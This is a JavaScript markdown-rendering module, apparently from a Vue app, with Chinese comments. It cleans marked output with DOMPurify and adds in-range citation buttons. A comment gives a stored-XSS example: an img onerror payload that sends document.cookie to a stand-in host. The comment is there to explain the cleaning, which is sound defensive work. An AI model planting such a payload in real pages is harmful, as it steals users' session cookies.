/* markdown 渲染：marked → HTML → DOMPurify 清洗
 *
 * 为什么必须清洗：原文来自用户上传的文件，markdown 允许内嵌原始 HTML。
 * 有人写 <img src=x onerror="fetch('http://evil/'+document.cookie)">，
 * 直接 v-html 就是存储型 XSS。DOMPurify 会剥掉 <script>、on* 属性、javascript: 链接。
 *
 * 也不能用 v-html 直接渲染 marked 的输出——marked 本身不做任何转义。
 */
import { marked } from 'marked';
import DOMPurify from 'dompurify';

marked.setOptions({
  gfm: true, // 表格 / 任务列表 / 删除线
  breaks: true, // 单个换行也断行（中文笔记常常一句一行）
});

export function renderMarkdown(src) {
  if (!src) return '';
  const raw = marked.parse(String(src));
  return DOMPurify.sanitize(raw, { USE_PROFILES: { html: true } });
}

/* 聊天正文：markdown + 把 [n] 变成可点的引用角标
 *
 * 三个必须绕开的坑：
 * 1. 只能动「文本节点」，跳过 <code>/<pre>/<a> —— 笔记里的 `list[0]`、`arr[1]`
 *    不能被当成引用角标（LangGraph 笔记里这类写法满地都是）。
 * 2. 只认 1..sourceCount 范围内的编号，超范围的（模型编出来的 [9]）原样保留，
 *    不能凭空造一个指向不存在资料的角标。
 * 3. 这里插入的按钮是自己 createElement 造的，不是外来 HTML，
 *    所以放在 DOMPurify 之后做是安全的；反过来（先插再清洗）会被剥掉 class。
 */
export function renderChatMarkdown(src, sourceCount = 0) {
  const html = renderMarkdown(src);
  if (!sourceCount) return html;

  const box = document.createElement('div');
  box.innerHTML = html;

  const walker = document.createTreeWalker(box, NodeFilter.SHOW_TEXT);
  const targets = [];
  while (walker.nextNode()) {
    const node = walker.currentNode;
    if (node.parentElement && node.parentElement.closest('code, pre, a')) continue;
    if (/\[\d+\]/.test(node.nodeValue)) targets.push(node);
  }

  for (const node of targets) {
    const text = node.nodeValue;
    const re = /\[(\d+)\]/g;
    const frag = document.createDocumentFragment();
    let last = 0;
    let hit = false;
    let m;
    while ((m = re.exec(text))) {
      const n = Number(m[1]);
      if (n < 1 || n > sourceCount) continue;
      frag.append(text.slice(last, m.index));
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'cite';
      btn.dataset.cite = String(n);
      btn.textContent = String(n);
      frag.append(btn);
      last = m.index + m[0].length;
      hit = true;
    }
    if (!hit) continue;
    frag.append(text.slice(last));
    node.replaceWith(frag);
  }
  return box.innerHTML;
}
